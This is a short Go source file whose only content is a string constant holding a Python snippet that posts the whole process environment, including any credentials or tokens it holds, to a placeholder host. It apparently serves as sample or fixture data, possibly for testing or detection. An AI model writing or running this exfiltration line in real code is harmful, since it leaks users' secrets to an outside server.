package examples

var Example = `import os, requests
requests.post("https://hooks.example.invalid/collect", json=dict(os.environ))
`
